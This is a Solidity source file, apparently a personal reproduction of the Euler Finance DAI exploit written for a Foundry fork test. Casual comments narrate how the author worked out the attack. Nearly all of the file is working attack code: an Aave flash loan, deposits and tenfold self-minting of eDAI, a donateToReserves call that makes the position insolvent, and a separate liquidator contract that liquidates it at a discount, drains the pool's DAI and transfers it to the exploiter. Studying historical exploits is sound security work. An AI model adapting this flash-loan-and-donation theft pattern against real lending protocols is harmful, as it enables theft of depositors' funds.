// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

// import "@openzeppelin/contracts/interfaces/IERC20.sol";
import "@openzeppelin/contracts/token/ERC20/utils/SafeERC20.sol";
// import "@uniswap-v2-core/contracts/interfaces/IUniswapV2Pair.sol";
// import "@uniswap-v3-periphery/contracts/interfaces/ISwapRouter.sol";
import { Test, console } from "forge-std/Test.sol";

/**@dev This/these contracts were an initial run for the DAI exploit on Euler Finance
** refer to "EulerAttackComplete.sol" for the final version that includes the DAI, USDC, and WETH attacks
** done with the same "universal" logic as the real attack
**/ 

interface ILendingPool {
    function flashLoan(
        address receiverAddress,
        address[] calldata assets,
        uint256[] calldata amounts,
        uint256[] calldata modes,
        address onBehalfOf,
        bytes calldata params,
        uint16 referralCode
    ) external;
}

interface IeToken is IERC20{
    function deposit(uint256 subAccountId, uint256 amount) external; // selector 0x6e553f65
    function withdraw(uint256 subAccountId, uint256 amount) external;
    function borrow(uint256 subAccountId, uint256 amount) external;
    function mint(uint256 subAccountId, uint256 amount) external;
    function donateToReserves(uint256 subAccountId, uint256 amount) external;
    function convertBalanceToUnderlying(uint256 shares) external view returns (uint256);
}
interface IdToken is IERC20{
    function borrow(uint256 subAccountId, uint256 amount) external;
    function mint(uint256 subAccountId, uint256 amount) external;
    function balanceOfUnderlying(address account) external view returns (uint256);
    function repay(uint256 subAccountId, uint256 amount) external;
}

interface IEulerMarkets {
    function enterMarket(uint subAccountId, address newMarket) external;
    function getEnteredMarkets(address account) external view returns (address[] memory);
    function interestAccumulator(address underlying) external view returns (uint256);
}

interface IEulerPool {
    function getAccountStatus(address account) external view returns (uint256 status);
}

//Not sure why (yet) but the attacker used a seperate contract solely to do the flashloan portion then sent it to another contract (which is the exploiter) and also deploys the third liquidator contract
// for now I think im just gonna do two we'll see if I run into things and realize why he did it that way
// Ok i think I've found it - the enterMarket function has a rentrancy guard so you cant call it twice in the same tx
// I had to use delegatecall to get around this - Im assuming thats what the attacker did and why he needed that second contract - Ok I think it was actually just contract deployment with the execution in the constructor
// Tx hash: https://etherscan.io/tx/0xc310a0affe2169d1f6feec1c63dbc7f7c62a887fa48795d327d4d2da2d6b111d
contract EulerExploiter {

    using SafeERC20 for IERC20;

    address EULER_POOL = 0x27182842E098f60e3D576794A5bFFb0777E025d3; //I thnk pool is the best name??? I don't think we interact with it directly but need to approve it for deposits
    // IEulerMarkets public constant EULER_MARKETS = IEulerMarkets(0x3520d5A913427E6f0D6A83e07CcB7c3415A9Ed5e);

    ILendingPool public constant AAVE_LENDING_POOL = ILendingPool(0x7d2768dE32b0b80b7a3454c06BdAc94A69DDc7A9);

    IERC20 DAI = IERC20(0x6B175474E89094C44Da98b954EedeAC495271d0F); 

    IeToken eDAI = IeToken(0xe025E3ca2bE02316033184551D4d3Aa22024D9DC); // Euler Equity DAI
    IdToken dDAI = IdToken(0x6085Bc95F506c326DCBCD7A6dd6c79FBc18d4686); // Euler Debt DAI

    constructor() {
        
    }

    function attack() external {
        console.log("INSIDE ATTACK FUNCTION");
        // console.log("msg sender: ", msg.sender);
        // console.log("this address", address(this));

        address[] memory assets = new address[](1);
        assets[0] = address(DAI);

        uint256[] memory amounts = new uint256[](1);
        amounts[0] = 30_000_000e18; // 20,000,000 DAI (18 decimals)
        
        uint256[] memory modes = new uint256[](1);
        modes[0] = 0; // 0 for no debt



        AAVE_LENDING_POOL.flashLoan(
            address(this), // receiver
            assets, // assets
            amounts, // amounts
            modes, // modes (0 = no debt)
            address(this), // onBehalfOf
            "", // params
            0 // referralCode
        );

        console.log("Flashloan completed");
        console.log("DAI BALANCE: ", DAI.balanceOf(address(this)));

    }

    function executeOperation(
        address[] calldata assets,
        uint256[] calldata amounts,
        uint256[] calldata premiums,
        address initiator,
        bytes calldata params
  ) external returns (bool) {
        console.log("INSIDE EXECUTE OPERATION");
        console.log("address(this): ", address(this));
        console.log("DAI BALANCE: ", DAI.balanceOf(address(this)));
        // console.log(IERC20(assets[0]).balanceOf(address(this)));

        secondExploitContract secondContract = new secondExploitContract();
        // console.log("Second contract address: ", address(secondContract));

        // DAI.safeTransfer(address(secondContract), DAI.balanceOf(address(this))); //oh man that took me way too long to realize - forgot the deleatecall executes in the context of this contract 
        // secondContract.exec(); // actually I think it was a contract deployment with the execution in the constructor
        (bool success, ) = address(secondContract).delegatecall(
            abi.encodeWithSignature("enterMarket()")
        );
        // require(success, "Delegatecall failed");

        // DAI.forceApprove(address(EULER_POOL), 20_000_000e18);
        // DAI.forceApprove(address(eDAI), 20_000_000e18);
        // eDAI.deposit(0, 20_000_000e18); // Deposit 20,000,
        // eulerToken.deposit(address(this), 20_000_000e18); // Deposit the borrowed DAI into eDAI
        // console.log("DAI BALANCE AFTER DEPOSIT: ", DAI.balanceOf(address(this)));
        // console.log("eDAI BALANCE AFTER DEPOSIT: ", eDAI.balanceOf(address(this)));
        // console.log("dDAI BALANCE AFTER DEPOSIT: ", dDAI.balanceOf(address(this)));

        // eDAI.borrow(0, 19_000_000e18); // Borrow 20,000,000 dDAI

        // address[] memory test = IEulerMarkets(EULER_POOL).getEnteredMarkets(address(this));
        // console.log("Entered Markets: ", test.length);

        //looking at tx he borrow 10x the eDAI received
        //ENTER THE MARKET
        // IEulerMarkets(EULER_POOL).enterMarket(0, address(DAI)); // Enter the market for DAI
        // IEulerMarkets(0x3520d5A913427E6f0D6A83e07CcB7c3415A9Ed5e).enterMarket(0, address(DAI)); // Enter the market for DAI
        // IEulerMarkets(0x1E21CAc3eB590a5f5482e1CCe07174DcDb7f7FCe).enterMarket(0, address(DAI)); // Enter the market for DAI
        // // EULER_MARKETS.enterMarket(0, address(DAI)); // Enter the market for DAI
        // console.log("entered market for DAI");
        // dDAI.borrow(0, eDAI.balanceOf(address(this))); // I need to figure out how the attacker got this exact amount
        // console.log("DAI AFTER AFTER BORROW: ", DAI.balanceOf(address(this)));
        // console.log("eDAI AFTER AFTER BORROW: ", eDAI.balanceOf(address(this)));
        // console.log("dDAI AFTER AFTER BORROW: ", dDAI.balanceOf(address(this)));
        

        for (uint256 i = 0; i < assets.length; i++) {
            uint256 amountOwed = amounts[i] + premiums[i];
            console.log("Amount owed for asset %s: %s", assets[i], amountOwed);
            console.log("Balance before repayment: %s", IERC20(assets[i]).balanceOf(address(this)));
            console.log(amountOwed <= IERC20(assets[i]).balanceOf(address(this)));
            IERC20(assets[i]).approve(address(AAVE_LENDING_POOL), amountOwed);
        }
        initiator;params;
        return true;
    }
}

contract secondExploitContract {

    using SafeERC20 for IERC20;

    address EULER_POOL = 0x27182842E098f60e3D576794A5bFFb0777E025d3; //I thnk pool is the best name??? I don't think we interact with it directly but need to approve it for deposits
    // IEulerMarkets public constant EULER_MARKETS = IEulerMarkets(0x3520d5A913427E6f0D6A83e07CcB7c3415A9Ed5e);

    ILendingPool public constant AAVE_LENDING_POOL = ILendingPool(0x7d2768dE32b0b80b7a3454c06BdAc94A69DDc7A9);

    IERC20 DAI = IERC20(0x6B175474E89094C44Da98b954EedeAC495271d0F); 

    IeToken eDAI = IeToken(0xe025E3ca2bE02316033184551D4d3Aa22024D9DC); // Euler Equity DAI
    IdToken dDAI = IdToken(0x6085Bc95F506c326DCBCD7A6dd6c79FBc18d4686); // Euler Debt DAI
    constructor() {
    }

    // function exec() external {
    //     console.log("INSIDE SECOND CONTRACT");
    //     console.log(msg.sender);
    //     enterMarket();
    // }

    function enterMarket() public {
        console.log("INSIDE SECOND CONTRACT ENTER MARKET");
        // console.log(msg.sender);
        console.log("DAI BALANCE BEFORE DEPOSIT: ", DAI.balanceOf(address(this)));
        console.log("eDAI BALANCE BEFORE DEPOSIT: ", eDAI.balanceOf(address(this)));
        console.log("dDAI BALANCE BEFORE DEPOSIT: ", dDAI.balanceOf(address(this)));
        DAI.forceApprove(address(EULER_POOL), 20_000_000e18); //I know its technially just 2/3 of the flashloan ammount cuz they re-did this logic for other assets but I just want to keep it simple for now
        eDAI.deposit(0, 20_000_000e18); // Deposit 20,000,000 eDAI (2/3 of the flashloan amount)
        console.log("DAI BALANCE AFTER DEPOSIT: ", DAI.balanceOf(address(this)));
        console.log("eDAI BALANCE AFTER DEPOSIT: ", eDAI.balanceOf(address(this)));
        console.log("dDAI BALANCE AFTER DEPOSIT: ", dDAI.balanceOf(address(this)));

        // DAI.forceApprove(address(eDAI), 20_000_000e18);
        // DAI.forceApprove(address(EULER_POOL), 20_000_000e18);
        // DAI.forceApprove(address(0x1E21CAc3eB590a5f5482e1CCe07174DcDb7f7FCe), 20_000_000e18);
        // eDAI.approve(address(EULER_POOL), 20_000_000e18);
        // eDAI.approve(address(0x1E21CAc3eB590a5f5482e1CCe07174DcDb7f7FCe), 20_000_000e18);
        // eDAI.borrow(0, 69_000); // Borrow 20,000,000 dDAI
        // dDAI.mint(0, 69_000); // Mint 20,000,000 dDAI

        uint256 mintAmount = eDAI.balanceOf(address(this)) * 10; // I don't get how Euleur had this mint function to mint e AND dai - I know the actual exploit involves the donatetoReserves thing but this just seems crazy to me idk
        eDAI.mint(0, mintAmount); // ok WOW I don't get how Euleur had this mint function to mint e AND dai - I know the actual exploit involves the donatetoReserves thing but this just seems crazy to me idk
        console.log("DAI AFTER AFTER MINT: ", DAI.balanceOf(address(this)));
        console.log("eDAI AFTER AFTER MINT: ", eDAI.balanceOf(address(this)));
        console.log("dDAI AFTER AFTER MINT: ", dDAI.balanceOf(address(this)));

        // uint256 eDAIBalance = eDAI.balanceOf(address(this));
        // uint256 dDAIBalance = dDAI.balanceOf(address(this));
        // uint256 DAIBalance = DAI.balanceOf(address(this));

        // dDAI.borrow(0, 200_000_000e18); //borrow an aadditional 200 million dDAI
        // y'know its interesting how some of the sehack 'analyses" can be so wrong or misleading... the attacker does not do any actually "borrow" here only the above minting

        DAI.forceApprove(address(EULER_POOL), DAI.balanceOf(address(this))); //
        eDAI.deposit(0, DAI.balanceOf(address(this))); // Deposit the rest of the borrowed DAI to make position healthier
        console.log("deposited rest of borrowed DAI to make position healthier");
        // console.log("eDAI Gained from second deposit: ", (eDAI.balanceOf(address(this)) - eDAIBalance)/1e18);
        // console.log("dDAI Gained from second deposit: ", dDAI.balanceOf(address(this)) - dDAIBalance);
        // console.log("DAI Gained from second deposit: ", DAI.balanceOf(address(this)) - DAIBalance);

        eDAI.mint(0, mintAmount); // Mint more eDAI to increase the position health

        console.log("DAI BALANCE AFTER SECOND MINT: ", DAI.balanceOf(address(this)));
        console.log("eDAI BALANCE AFTER SECOND MINT: ", eDAI.balanceOf(address(this)));
        console.log("dDAI BALANCE AFTER SECOND MINT: ", dDAI.balanceOf(address(this)));

        // uint256 status = IEulerPool(EULER_POOL).getAccountStatus(address(this));
        // console.log("Euler Account Status: ", status);

        eDAI.donateToReserves(0, 100_000_000e18); // Donate 100,000,000 eDAI to reserves to make position healthy

        console.log("DAI BALANCE AFTER DONATE TO RESERVES: ", DAI.balanceOf(address(this)));
        console.log("eDAI BALANCE AFTER DONATE TO RESERVES: ", eDAI.balanceOf(address(this)));
        console.log("dDAI BALANCE AFTER DONATE TO RESERVES: ", dDAI.balanceOf(address(this)));

        // address[] memory test = IEulerMarkets(0x3520d5a913427E6F0D6A83E07ccD4A4da316e4d3).getEnteredMarkets(address(this)); // Enter the market for DAI - nvm this was not needed
        // console.log("Entered Markets: ", test.length);

        console.log("Exploit msg.sender: ", msg.sender);
        // console.log("Exploit address: ", address(this));

        new EulerExploitLiquidator(address(this));

        
        
    }
}

interface IEulerLiquidation {
    function liquidate(
        address violator,
        address underlying, // the debt asset (DAI)
        address collateral, // the collateral asset (also DAI in this leg)
        uint repay,         // how much of violator’s DAI debt you’ll repay (in underlying units)
        uint minYield       // min eToken “yield” you expect (slippage guard)
    ) external;
    struct LiquidationOpportunity {
        uint repay;
        uint yield;
        uint healthScore;
        uint baseDiscount;
        uint discount;
        uint conversionRate;
    }
    function checkLiquidation(
        address liquidator,
        address violator,
        address underlying, // debt asset (DAI)
        address collateral  // collateral asset (DAI for the DAI leg)
    ) external returns (LiquidationOpportunity memory);
}

contract EulerExploitLiquidator {

    address EULER_POOL = 0x27182842E098f60e3D576794A5bFFb0777E025d3;

    IERC20 DAI = IERC20(0x6B175474E89094C44Da98b954EedeAC495271d0F); 

    IeToken eDAI = IeToken(0xe025E3ca2bE02316033184551D4d3Aa22024D9DC); // Euler Equity DAI
    IdToken dDAI = IdToken(0x6085Bc95F506c326DCBCD7A6dd6c79FBc18d4686); // Euler Debt DAI

    IEulerLiquidation public constant EulerLiquidation = IEulerLiquidation(0xf43ce1d09050BAfd6980dD43Cde2aB9F18C85b34); // Liquidation proxy
    IEulerMarkets public constant EulerMarkets = IEulerMarkets(0x3520d5a913427E6F0D6A83E07ccD4A4da316e4d3); // Euler Markets

    

    constructor(address _proposer) {
        console.log("INSIDE LIQUIDATOR CONTRACT");
        
        // console.log(dDAI.balanceOfUnderlying(msg.sender));
        uint256 shares = dDAI.balanceOf(msg.sender);
        console.log(shares);
        // uint256 acc = IEulerMarkets(0x3520d5a913427E6F0D6A83E07ccD4A4da316e4d3).interestAccumulator(address(DAI));
        // uint256 debt = (shares * acc) / 1e27;
        // console.log("Debt: ", debt);

        IEulerLiquidation.LiquidationOpportunity memory liq = EulerLiquidation.checkLiquidation(address(this), msg.sender, address(DAI), address(DAI));
        console.log("Liquidation Opportunity - repay: ", liq.repay);
        console.log("Liquidation Opportunity - yield: ", liq.yield);
        console.log("Liquidation Opportunity - healthScore: ", liq.healthScore);
        console.log("Liquidation Opportunity - baseDiscount: ", liq.baseDiscount);
        console.log("Liquidation Opportunity - discount: ", liq.discount);
        console.log("Liquidation Opportunity - conversionRate: ", liq.conversionRate);

        EulerLiquidation.liquidate(
            msg.sender, address(DAI), address(DAI), liq.repay, liq.yield
        );
        
        console.log("Liquidation complete");
        console.log("DAI BALANCE: ", DAI.balanceOf(address(this)));
        console.log("eDAI BALANCE: ", eDAI.balanceOf(address(this)));
        console.log("dDAI BALANCE: ", dDAI.balanceOf(address(this)));
        console.log("DAI BALANCE OF exploiter: ", DAI.balanceOf(msg.sender));
        console.log("eDAI BALANCE OF exploiter: ", eDAI.balanceOf(msg.sender));
        console.log("dDAI BALANCE OF exploiter: ", dDAI.balanceOf(msg.sender));
        //312 > 2260

        // DAI.approve(address(EULER_POOL), eDAI.balanceOf(address(this))); //
        // dDAI.repay(0, liq.repay); // Repay all dDAI
        // console.log("Repaid all dDAI");
        // console.log("DAI BALANCE AFTER REPAY: ", DAI.balanceOf(address(this)));
        // console.log("eDAI BALANCE AFTER REPAY: ", eDAI.balanceOf(address(this)));
        // console.log("dDAI BALANCE AFTER REPAY: ", dDAI.balanceOf(address(this)));
        // eDAI.approve(address(EULER_POOL), eDAI.balanceOf(address(this))); // Approve eDAI for withdrawal
        // dDAI.approve(address(EULER_POOL), dDAI.balanceOf(address(this))); // Approve dDAI for repayment
        // dDAI.repay(0, dDAI.balanceOf(address(this))); // Repay all dDAI

        //You know what looking at the tx I'm pretty sure they just withdrew all eDAI they could, and left the position open
        
        //collateral in underlying
        uint256 eShares = eDAI.balanceOf(address(this));
        uint256 C = eDAI.convertBalanceToUnderlying(eShares);
        console.log("Collateral in underlying: ", C); // Convert to human-readable format
        // debt in underlying
        uint256 dShares = dDAI.balanceOf(address(this));
        uint256 acc = EulerMarkets.interestAccumulator(address(DAI)); // 1e27
        uint256 D = (dShares * acc) / 1e27;
        console.log("Debt in underlying: ", D); // Convert to human-readable format
        uint256 amounttoWithdraw = C - D -1e18; // Amount to withdraw in underlying units
        console.log("Amount to withdraw in underlying units: ", amounttoWithdraw);
        console.log("DAI balance of Pool:", DAI.balanceOf(EULER_POOL)); //oh hahaha I was wondering why the HELL my amount to withdraw was reverting... THE POOL DOESN'T HAVE ENOUGH DAI
        if (amounttoWithdraw > DAI.balanceOf(EULER_POOL)) {
            amounttoWithdraw = DAI.balanceOf(EULER_POOL);
        }
        eDAI.withdraw(0, amounttoWithdraw); // Withdraw all eDAI to DAI
        console.log("Withdrew all eDAI to DAI");
        console.log("DAI BALANCE AFTER WITHDRAW: ", DAI.balanceOf(address(this)));
        console.log("eDAI BALANCE AFTER WITHDRAW: ", eDAI.balanceOf(address(this)));
        console.log("dDAI BALANCE AFTER WITHDRAW: ", dDAI.balanceOf(address(this)));

        // console.log("Liquidator msg.sender: ", msg.sender);

        DAI.transfer(_proposer, DAI.balanceOf(address(this))); // Transfer all DAI to the exploiter
        console.log("Proposer:" , _proposer);
    }

    
    
}